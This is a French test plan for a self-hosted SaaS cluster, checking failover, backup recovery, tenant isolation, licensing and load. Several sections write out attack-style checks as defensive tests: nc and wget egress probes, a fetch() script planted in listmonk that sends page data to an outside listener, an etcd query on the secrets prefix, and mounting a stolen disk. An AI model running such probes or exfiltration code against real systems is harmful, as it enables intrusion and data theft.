# Les 14 tests qui décident de la viabilité

Quatre questions : une écriture confirmée peut-elle disparaître (A) ? quelqu'un d'autre que la PME peut-il lire ses
données (B) ? peut-on utiliser le logiciel hébergé sans payer (C) ? le service revient-il seul (D) ?

## Règles

1. **Échec immédiat** : une écriture confirmée absente ensuite, une bascule non demandée, une réparation manuelle.
2. Trois verdicts : **PASS**, **FAIL**, **NON PROUVÉ** (il manque une preuve). « Non prouvé » n'est pas un succès.
3. Le **pire passage** compte, pas la moyenne. Écrire « 0 perte en N passages », jamais « aucune perte possible ».
4. **Témoin positif** : avant de conclure « introuvable » ou « refusé », vérifier que le même contrôle trouve ou accepte ce qu'il doit.
5. Les seuils se valident avant la campagne. Ceux marqués (p) sont des propositions, les autres viennent d'ADR-006.

`PILOTE` = `python3 tools/campagne/campagne.py -i tools/campagne/inventaire.json lancer`.
Ajouter `--version <étiquette Git>` à chaque lancement. Les verdicts, les mesures et les journaux vont dans `resultats/`.

---

## A. Ne rien perdre

### V1. Courant coupé sur le primaire, puis retour
`PILOTE coupure_primaire --passages 50`

| KPI | Seuil |
|---|---|
| Écritures confirmées perdues | 0 |
| Interruption des écritures | ≤ 5 s |
| Retour du cluster complet | ≤ 5 min (p), sans intervention |

### V2. Réplique en retard
La réplique s'éteint, le primaire écrit seul, puis il tombe. La réplique revient **seule**, avec des données anciennes.
Elle ne doit pas prendre sa place : un service arrêté vaut mieux que des factures perdues.

`PILOTE replique_en_retard --passages 20`

| KPI | Seuil |
|---|---|
| Écritures confirmées perdues | 0 |
| Promotion de la réplique en retard pendant 5 min | jamais |

### V3. Le primaire disparaît sans s'éteindre
`PILOTE isolement_primaire --passages 30` puis `PILOTE veille_primaire --passages 30`

| KPI | Seuil |
|---|---|
| Écritures confirmées perdues (dont celles confirmées par l'ancien primaire) | 0 |
| Interruption | ≤ 8 s |

### V4. Perte totale des deux serveurs
En dernier : il efface le cluster. Prérequis : `/amane/admin/recuperation` configurée, trois feuilles en main.
**Les étapes avec la passphrase et les parts se font à la main, jamais par un script ou une IA.**

1. Référence, sur le primaire :
   `docker exec amane-postgresql psql -U postgres -d application -Atc "select count(*), md5(string_agg(email, ',' order by email)) from subscribers"`
2. `docker exec ss-node ss-node sauvegarder` : les bases `amane` et `application` doivent être déposées.
3. Noter l'heure. Détruire les trois VM et leurs disques, puis les recréer (INSTALLATION § 3). Le VPS n'est pas touché.
4. Portail : désactiver les anciennes machines. Réinstaller le serveur 1.
5. `docker exec -it ss-node ss-node recuperer`, dans cet ordre : passphrase fausse et deux bonnes parts ; bonne
   passphrase et une part mal recopiée ; bonne passphrase et deux bonnes parts.
6. `docker restart ss-node` ; `docker exec ss-node ss-node restaurer --base amane --jour <1 à 7, 1 = lundi>` ; pareil avec
   `--base application` ; `docker restart amane-application`.
7. Refaire l'étape 1, se connecter à listmonk, **ajouter un contact**.

| KPI | Seuil |
|---|---|
| Nombre et empreinte des contacts | identiques |
| Ajouter un contact après restauration | fonctionne |
| Passphrase ou part fausse | refusée |
| De la perte au premier ajout | ≤ 2 h (p) |
| Données perdues au pire | ≤ 24 h : à accepter ou à réduire |

Refaire une fois avec `recuperer --bloc`, relais arrêté : la feuille seule doit suffire à retrouver la clé.
Mesurer aussi la plus grosse base restaurable : le relais refuse plus de 1 Gio chiffré, et la restauration charge tout en mémoire.

---

## B. Ne rien laisser voir

### V5. Chercher une donnée de la PME chez l'éditeur
1. Créer dans listmonk le contact `canari-7f3a@pme-test.invalid`, puis `ss-node sauvegarder`.
2. Témoin positif sur le primaire (attendu : 1) :
   `docker exec amane-postgresql psql -U postgres -d application -Atc "select count(*) from subscribers where email like 'canari-7f3a%'"`
3. Sur le VPS, compter les occurrences :

```bash
sudo grep -rlaF canari-7f3a /opt/elbaraa-relay/blobs | wc -l                  # 0
sudo grep -rlaF PGDMP /opt/elbaraa-relay/blobs | wc -l                        # 0 : pas d'archive PostgreSQL en clair
sudo docker exec postgres-primary pg_dump -U postgres saas_editor | grep -c canari-7f3a    # 0
sudo docker exec postgres-primary pg_dump -U postgres saas_editor | grep -c amane-m1       # > 0 : témoin positif
for c in ss-relay saas_editor_backend saas_editor_frontend saas_editor_proxy_tls; do sudo docker logs $c 2>&1 | grep -c canari-7f3a; done   # 0
```

Le contrôle `PGDMP` est indispensable : une archive non chiffrée est compressée et cacherait le canari.

### V6. Une application malveillante
**a) Depuis le serveur**, dans le conteneur de l'application. La première ligne est le témoin positif, les autres doivent échouer.

```bash
A="docker exec amane-application"
$A nc -z -w3 amane-haproxy 5000 && echo "base jointe"
$A wget -T5 -qO- http://1.1.1.1/ ; $A nslookup example.com
$A nc -z -w3 192.168.122.1 443 ; $A nc -z -w3 192.168.122.12 2379 ; $A nc -z -w3 192.168.122.12 5432
$A nc -z -w3 192.168.122.11 2379 ; $A nc -z -w3 192.168.122.11 5432      # sa propre machine
```

Ajouter la passerelle du réseau de l'application (`docker network inspect`) : un réseau interne peut encore joindre son hôte.

**b) Par le navigateur.** Sur ta machine : `python3 -m http.server 19999`. Dans listmonk, Réglages, Apparence, script
d'administration (il joue l'éditeur malveillant) :
`fetch('http://192.168.122.1:19999/vol?d='+encodeURIComponent(document.title),{mode:'no-cors'})`.
Ouvrir listmonk, regarder si `/vol` arrive, puis retirer le script.

| KPI | Seuil |
|---|---|
| Sorties depuis le conteneur | 0 |
| Donnée reçue par un autre serveur via le navigateur | 0 |

### V7. Un autre poste du réseau de la PME
Depuis ta machine, qui n'est pas membre du cluster. **Garder `keys_only`** : on ne lit jamais les valeurs.

```bash
for ip in 192.168.122.11 192.168.122.12 192.168.122.13; do
  curl -s -m5 http://$ip:2379/v3/kv/range -d '{"key":"L2FtYW5lL3NlY3JldHMv","range_end":"L2FtYW5lL3NlY3JldHMw","keys_only":true,"serializable":true}'; echo
  for p in 2379 2380 5432 8008; do nc -z -w3 $ip $p && echo "$ip:$p OUVERT"; done
done
```

| KPI | Seuil |
|---|---|
| Clés de secrets visibles | 0 |
| Ports du cluster joignables de l'extérieur | 0 |

### V8. Une machine est volée
1. Éteindre `amane-m2`, monter son disque sur ta machine (`sudo guestmount -a amane-m2.qcow2 -i --ro /mnt`) et chercher le canari dans
   `/mnt/var/lib/docker/volumes`. Trouvé = disque non chiffré, donc tout est lisible.
2. Refaire avec une VM dont le disque est chiffré par LUKS. Vérifier que le portail affiche bien l'état de chaque machine.
3. Sur une copie du banc : `ss-node delist <machine>` sur le serveur restant, puis vérifier que ce serveur sait encore sauvegarder
   **et restaurer**, et que l'autre ne lit plus les nouvelles sauvegardes.

---

## C. Protéger l'éditeur du SaaS

Le logiciel tourne sur une machine que le client contrôle : il pourra toujours le copier. On mesure ce qui est possible
**sans payer**, et qui le verra.

### V9. Utiliser sans payer
- **a)** Au portail, échéance de la licence à hier. Ajouter un contact toutes les 30 s ; noter le refus. La lecture doit rester possible. Remettre l'échéance.
- **b)** Fermer le tunnel, puis échéance à hier. Attendre 30 min, ajouter un contact.
- **c)** Installer un troisième serveur avec une licence de deux postes.

| KPI | Seuil |
|---|---|
| a) Lecture seule, puis retour | ≤ 2 min chacun (p) |
| b) Portail injoignable, licence expirée | lecture seule après un délai de grâce **à décider** |
| c) Machine en trop | refusée, etcd toujours à 3 membres |

### V10. Copier le logiciel
Chronométrer `docker save $(docker inspect -f '{{.Image}}' amane-application) -o copie.tar`, le charger sur ta machine, le lancer
avec un PostgreSQL ordinaire. Puis chercher des secrets (`docker history --no-trunc`, `docker inspect`) et du code source lisible.
Le faire avec une application compilée (listmonk) et une application interprétée (Python, PHP ou JavaScript).

| KPI | Seuil |
|---|---|
| Secrets de l'éditeur dans l'image | 0 |
| Temps de copie, code source lisible | mesurés, à écrire dans l'offre ; pas de seuil |

### V11. Télécharger sans être client
Depuis ta machine, avec le digest du manifeste : sans identifiant, avec ceux d'une autre PME sans cette application,
puis avec ceux de la bonne PME (témoin positif).

```bash
R=https://192.168.122.1/v2/editeurs/listmonk/manifests/sha256:<digest>
curl -sk -o /dev/null -w '%{http_code}\n' $R                               # 401
curl -sk -o /dev/null -w '%{http_code}\n' -u "<id autre PME>:<son jeton>" $R     # 401 ou 403
curl -sk -o /dev/null -w '%{http_code}\n' -u "<id PME Banc>:<son jeton>" $R      # 200
```

---

## D. Tenir sans informaticien

### V12. Stabilité
`PILOTE rest_fige --passages 50` (l'API de Patroni se fige 1,5 s), puis `PILOTE calme --duree 86400`, une fois avec chaque serveur primaire.

| KPI | Seuil |
|---|---|
| Bascules non demandées | 0 |
| Plus longue interruption | ≤ 2 s (p) |

Refaire `rest_fige` avec l'horloge d'un serveur avancée de 10 minutes
(`timedatectl set-ntp false; date -s '+10 min'`), puis la remettre.

### V13. Tout s'éteint, tout se rallume
```bash
PILOTE redemarrage_temoin  --passages 20
PILOTE extinction_generale --passages 20
PILOTE extinction_decalee  --passages 5
```
Refaire `extinction_generale` avec le tunnel fermé : la PME doit redémarrer sans l'éditeur.

| KPI | Seuil |
|---|---|
| Commande tapée pour réparer | 0 |
| Cluster sain après le rallumage | ≤ 10 min (p) |
| Écritures confirmées perdues | 0 |

### V14. Beaucoup de monde en même temps
k6 tourne sur ta machine. Créer dans listmonk un utilisateur d'API `banc`, puis `read -rs BANC_JETON; export BANC_JETON`.

```bash
cd tools/campagne/charge
k6 run --log-format raw --console-output C0a-ack.txt -e ESSAI=C0a -e CIBLE=http://192.168.122.11:9001 charge.js
python3 preuve_charge.py verifier --cible http://192.168.122.11:9001 C0a-ack.txt
```

| Code | Charge | KPI |
|---|---|---|
| `C0a` | 10 000 contacts de départ | aucune erreur |
| `C1a` | 100 requêtes/s, 10 min | < 1 % d'erreurs, lectures p95 < 300 ms, écritures p95 < 1 s (p) |
| `C2a` | 50, 100, 200 puis 500 personnes | jusqu'à 100 : < 1 % d'erreurs, p95 < 1 s (p) ; au-delà, on mesure |
| `C5a` | 20 envois de 50 Mo à la fois | aucun conteneur tué (`docker inspect -f '{{.State.OOMKilled}}'`) |
| `C8a` | 100 requêtes/s **pendant** `PILOTE coupure_primaire` ; viser le serveur non coupé | 0 perte |
| `C9a` | 100 personnes sur la page des contacts | le portail signale l'application gelée en ≤ 2 min (p) |

`C9a` en dernier : listmonk reste gelé jusqu'à `docker restart amane-application`. Les chiffres dépendent de ta machine :
noter le modèle de processeur et de disque.
